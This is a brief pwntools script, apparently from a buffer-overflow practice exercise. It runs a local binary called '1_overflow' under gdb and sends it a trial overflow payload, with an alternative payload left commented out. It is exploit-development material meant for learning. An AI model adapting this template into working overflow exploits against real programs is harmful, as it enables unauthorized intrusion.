from pwn import *
context(arch='amd64', os='linux', log_level='debug')
r = process('1_overflow')
#payload = b'0x1122334455667788'
payload = b'0xe955667788'
gdb.attach(r)
r.sendline(payload)
r.interactive()